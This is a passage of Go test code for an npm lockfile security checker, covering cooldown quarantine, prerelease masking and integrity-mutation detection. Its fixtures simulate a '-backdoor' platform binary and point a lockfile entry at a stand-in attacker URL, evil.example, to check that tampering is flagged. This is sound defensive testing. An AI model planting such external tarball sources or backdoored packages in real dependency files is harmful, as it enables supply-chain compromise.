		CompareProfile: policy.ProfileStrict,
		Now:            func() time.Time { return fixedNow },
	})
	if err != nil {
		t.Fatal(err)
	}
	if !repAged.Passed || repAged.Allowed != 1 || repAged.Quarantined != 0 {
		t.Fatalf("expected aged platform-binary upgrade to pass in balanced, got %+v", repAged)
	}
	if repAged.PolicyComparison == nil || len(repAged.PolicyComparison.NewlyQuarantined) != 1 {
		t.Fatalf("expected strict dry-run to quarantine platform-binary recompile, got %+v", repAged.PolicyComparison)
	}

	// 2. Young (<72h) platform-binary upgrade -> QUARANTINE (security finding, OperationalErrors=0).
	repYoung, err := Evaluate(context.Background(), Lockfile{Entries: []Entry{v2Entry}}, Lockfile{Entries: []Entry{v3Entry}}, Options{
		RegistryURL: srv.URL,
		Profile:     policy.ProfileBalanced,
		Now:         func() time.Time { return fixedNow },
	})
	if err != nil {
		t.Fatal(err)
	}
	if repYoung.Passed || repYoung.Quarantined != 1 || repYoung.OperationalErrors != 0 || !repYoung.HasSecurityBlockingFindings() {
		t.Fatalf("expected young (<72h) platform-binary upgrade to quarantine as security finding, got %+v", repYoung)
	}
	if !strings.Contains(repYoung.Items[0].Reason, "younger than 72h") {
		t.Fatalf("expected 72h cooldown reason, got %q", repYoung.Items[0].Reason)
	}

	// 3. Aged platform-binary ChangeAdded -> single packument fetch populates both prev & next PublishedAt -> ALLOW_FAST_LANE.
	repAdded, err := Evaluate(context.Background(), Lockfile{}, Lockfile{Entries: []Entry{v2Entry}}, Options{
		RegistryURL: srv.URL,
		Profile:     policy.ProfileBalanced,
		Now:         func() time.Time { return fixedNow },
	})
	if err != nil {
		t.Fatal(err)
	}
	if !repAdded.Passed || repAdded.Allowed != 1 || repAdded.Items[0].BaselineSource != "registry_aged_predecessor" {
		t.Fatalf("expected aged added platform-binary to pass against aged predecessor, got %+v", repAdded)
	}

	// 4. Packument HTTP 503 during platform-binary timestamp lookup -> operational error (not security quarantine).
	packStatus = http.StatusServiceUnavailable
	repPackOutage, err := Evaluate(context.Background(), Lockfile{Entries: []Entry{v1Entry}}, Lockfile{Entries: []Entry{v2Entry}}, Options{
		RegistryURL: srv.URL,
		Profile:     policy.ProfileBalanced,
		Now:         func() time.Time { return fixedNow },
	})
	if err != nil {
		t.Fatal(err)
	}
	if repPackOutage.Passed || repPackOutage.OperationalErrors != 1 || repPackOutage.HasSecurityBlockingFindings() {
		t.Fatalf("expected packument 503 to report operational error, got %+v", repPackOutage)
	}
}

func TestOnlineLockdiffSharpPrereleaseParityAndSemverBinaryMasking(t *testing.T) {
	elf0 := append([]byte{0x7f, 'E', 'L', 'F', 2, 1, 1, 0}, bytes.Repeat([]byte("0"), 64)...)
	elfA := append([]byte{0x7f, 'E', 'L', 'F', 2, 1, 1, 0}, bytes.Repeat([]byte("a"), 64)...)
	elfB := append([]byte{0x7f, 'E', 'L', 'F', 2, 1, 1, 0}, bytes.Repeat([]byte("b"), 64)...)
	elfC := append([]byte{0x7f, 'E', 'L', 'F', 2, 1, 1, 0}, bytes.Repeat([]byte("c"), 64)...)

	const pkg = "@img/sharp-linux-x64"
	vAnchorTgz, vAnchorSRI := makePlatformBinaryTarball(t, pkg, "0.35.4", "lib/sharp-linux-x64-0.35.4.node", elf0)
	vStablePrevTgz, vStablePrevSRI := makePlatformBinaryTarball(t, pkg, "0.35.5", "lib/sharp-linux-x64-0.35.5.node", elfA)
	vRCTgz, vRCSRI := makePlatformBinaryTarball(t, pkg, "0.35.6-rc.0", "lib/sharp-linux-x64-0.35.6-rc.0.node", elfB)
	vFinalTgz, vFinalSRI := makePlatformBinaryTarball(t, pkg, "0.35.6", "lib/sharp-linux-x64-0.35.6.node", elfC)
	vBackdoorTgz, vBackdoorSRI := makePlatformBinaryTarball(t, pkg, "0.35.7", "lib/sharp-linux-x64-0.35.7-backdoor.node", elfC)

	fixedNow := time.Date(2026, 6, 15, 12, 0, 0, 0, time.UTC)
	includeStablePrev := true

	cleanOSV := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"vulns":[]}`))
	}))
	defer cleanOSV.Close()

	var srv *httptest.Server
	srv = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/@img/sharp-linux-x64":
			w.Header().Set("Content-Type", "application/json")
			times := map[string]string{
				"0.35.6-rc.0": fixedNow.Add(-14 * 24 * time.Hour).Format(time.RFC3339),
				"0.35.6":      fixedNow.Add(-10 * 24 * time.Hour).Format(time.RFC3339),
				"0.35.7":      fixedNow.Add(-9 * 24 * time.Hour).Format(time.RFC3339),
			}
			versions := map[string]any{
				"0.35.6-rc.0": map[string]any{"dist": map[string]string{"tarball": srv.URL + "/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.6-rc.0.tgz", "integrity": vRCSRI}},
				"0.35.6":      map[string]any{"dist": map[string]string{"tarball": srv.URL + "/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.6.tgz", "integrity": vFinalSRI}},
				"0.35.7":      map[string]any{"dist": map[string]string{"tarball": srv.URL + "/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.7.tgz", "integrity": vBackdoorSRI}},
			}
			if includeStablePrev {
				times["0.35.4"] = fixedNow.Add(-60 * 24 * time.Hour).Format(time.RFC3339)
				times["0.35.5"] = fixedNow.Add(-30 * 24 * time.Hour).Format(time.RFC3339)
				versions["0.35.4"] = map[string]any{"dist": map[string]string{"tarball": srv.URL + "/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.4.tgz", "integrity": vAnchorSRI}}
				versions["0.35.5"] = map[string]any{"dist": map[string]string{"tarball": srv.URL + "/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.5.tgz", "integrity": vStablePrevSRI}}
			}
			_ = json.NewEncoder(w).Encode(map[string]any{"time": times, "versions": versions})
		case "/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.4.tgz":
			_, _ = w.Write(vAnchorTgz)
		case "/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.5.tgz":
			_, _ = w.Write(vStablePrevTgz)
		case "/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.6-rc.0.tgz":
			_, _ = w.Write(vRCTgz)
		case "/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.6.tgz":
			_, _ = w.Write(vFinalTgz)
		case "/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.7.tgz":
			_, _ = w.Write(vBackdoorTgz)
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()

	finalEntry := Entry{Package: pkg, Version: "0.35.6", Resolved: srv.URL + "/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.6.tgz", Integrity: vFinalSRI, SHA512: ParseIntegritySHA512(vFinalSRI)}

	// 1. When both stable 0.35.5 (anchored on 0.35.4) and prerelease 0.35.6-rc.0
	// exist, stable target 0.35.6 prefers stable 0.35.5 (matching proxy) and
	// passes fast-lane.
	repStable, err := Evaluate(context.Background(), Lockfile{}, Lockfile{Entries: []Entry{finalEntry}}, Options{
		RegistryURL: srv.URL,
		Profile:     policy.ProfileBalanced,
		Now:         func() time.Time { return fixedNow },
	})
	if err != nil {
		t.Fatal(err)
	}
	if !repStable.Passed || repStable.Items[0].Change.PrevVersion != "0.35.5" {
		t.Fatalf("expected stable predecessor 0.35.5 and ALLOW_FAST_LANE, got %+v", repStable)
	}

	// 2. When only aged genesis prerelease 0.35.6-rc.0 exists (with answered
	// clean OSV, matching proxy's aged_platform_binary_genesis rule), prerelease
	// filename suffix `-rc.0` is masked so 0.35.6-rc.0 -> 0.35.6 passes fast-lane.
	includeStablePrev = false
	repRC, err := Evaluate(context.Background(), Lockfile{}, Lockfile{Entries: []Entry{finalEntry}}, Options{
		RegistryURL: srv.URL,
		Profile:     policy.ProfileBalanced,
		OSVClient:   osv.NewClient(osv.Options{BaseURL: cleanOSV.URL, Timeout: time.Second}),
		Now:         func() time.Time { return fixedNow },
	})
	if err != nil {
		t.Fatal(err)
	}
	if !repRC.Passed || repRC.Items[0].Change.PrevVersion != "0.35.6-rc.0" {
		t.Fatalf("expected prerelease fallback 0.35.6-rc.0 to normalize and pass, got %+v", repRC)
	}

	// 3. Unrecognized non-prerelease suffix (`-backdoor`) must NOT be masked and
	// must still quarantine.
	backdoorEntry := Entry{Package: pkg, Version: "0.35.7", Resolved: srv.URL + "/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.7.tgz", Integrity: vBackdoorSRI, SHA512: ParseIntegritySHA512(vBackdoorSRI)}
	repBad, err := Evaluate(context.Background(), Lockfile{Entries: []Entry{finalEntry}}, Lockfile{Entries: []Entry{backdoorEntry}}, Options{
		RegistryURL: srv.URL,
		Profile:     policy.ProfileBalanced,
		Now:         func() time.Time { return fixedNow },
	})
	if err != nil {
		t.Fatal(err)
	}
	if repBad.Passed || repBad.Quarantined != 1 {
		t.Fatalf("expected unrecognized -backdoor binary suffix to quarantine, got %+v", repBad)
	}
}

func TestComputeChanges_OmittedResolvedMatchesDefaultRegistryOnNPM(t *testing.T) {
	t.Parallel()

	sriA := fakeSRI("pkg-a-1.0.0")
	sriScoped := fakeSRI("scope-b-2.3.4")
	sriMutated := fakeSRI("pkg-a-tampered")

	explicitLock := Lockfile{
		Format: FormatNPM,
		Entries: []Entry{
			{
				Package:   "pkg-a",
				Version:   "1.0.0",
				Resolved:  "https://registry.npmjs.org/pkg-a/-/pkg-a-1.0.0.tgz",
				Integrity: sriA,
				SHA512:    ParseIntegritySHA512(sriA),
			},
			{
				Package:   "@scope/pkg-b",
				Version:   "2.3.4",
				Resolved:  "https://registry.npmjs.org/@scope/pkg-b/-/pkg-b-2.3.4.tgz",
				Integrity: sriScoped,
				SHA512:    ParseIntegritySHA512(sriScoped),
			},
		},
	}

	omittedLock := Lockfile{
		Format: FormatNPM,
		Entries: []Entry{
			{
				Package:   "pkg-a",
				Version:   "1.0.0",
				Integrity: sriA,
				SHA512:    ParseIntegritySHA512(sriA),
			},
			{
				Package:   "@scope/pkg-b",
				Version:   "2.3.4",
				Integrity: sriScoped,
				SHA512:    ParseIntegritySHA512(sriScoped),
			},
		},
	}

	// 1. Plain npm -> douse-normalized lockfile (resolved omitted): zero changes.
	if changes, removed := ComputeChanges(explicitLock, omittedLock, defaultRegistryURL, nil); len(changes) != 0 || removed != 0 {
		t.Fatalf("explicit -> omitted: got changes=%+v removed=%d, want none", changes, removed)
	}
	// 2. douse-normalized -> plain npm lockfile (resolved restored): zero changes.
	if changes, removed := ComputeChanges(omittedLock, explicitLock, defaultRegistryURL, nil); len(changes) != 0 || removed != 0 {
		t.Fatalf("omitted -> explicit: got changes=%+v removed=%d, want none", changes, removed)
	}

	// 3. Omitting resolved while mutating integrity MUST still flag ChangeIntegrityMutation.
	mutatedHash := Lockfile{
		Format: FormatNPM,
		Entries: []Entry{
			{
				Package:   "pkg-a",
				Version:   "1.0.0",
				Integrity: sriMutated,
				SHA512:    ParseIntegritySHA512(sriMutated),
			},
			omittedLock.Entries[1],
		},
	}
	changes, _ := ComputeChanges(explicitLock, mutatedHash, defaultRegistryURL, nil)
	if len(changes) != 1 || changes[0].Kind != ChangeIntegrityMutation || changes[0].Package != "pkg-a" {
		t.Fatalf("mutated hash with omitted resolved: got %+v, want single ChangeIntegrityMutation for pkg-a", changes)
	}

	// 4. Moving from omitted resolved to an external/non-default URL MUST still flag ChangeIntegrityMutation.
	evilURL := Lockfile{
		Format: FormatNPM,
		Entries: []Entry{
			{
				Package:   "pkg-a",
				Version:   "1.0.0",
				Resolved:  "https://evil.example/pkg-a-1.0.0.tgz",
				Integrity: sriA,
				SHA512:    ParseIntegritySHA512(sriA),
			},
			omittedLock.Entries[1],
		},
	}
	changes, _ = ComputeChanges(omittedLock, evilURL, defaultRegistryURL, nil)
	if len(changes) != 1 || changes[0].Kind != ChangeIntegrityMutation || !changes[0].NonRegistry {
		t.Fatalf("omitted -> external URL: got %+v, want single non-registry ChangeIntegrityMutation", changes)
	}

	// 5. Moving from a non-default URL to omitted resolved MUST still flag ChangeIntegrityMutation.
	changes, _ = ComputeChanges(evilURL, omittedLock, defaultRegistryURL, nil)
	if len(changes) != 1 || changes[0].Kind != ChangeIntegrityMutation {
		t.Fatalf("external URL -> omitted: got %+v, want single ChangeIntegrityMutation", changes)
	}
}
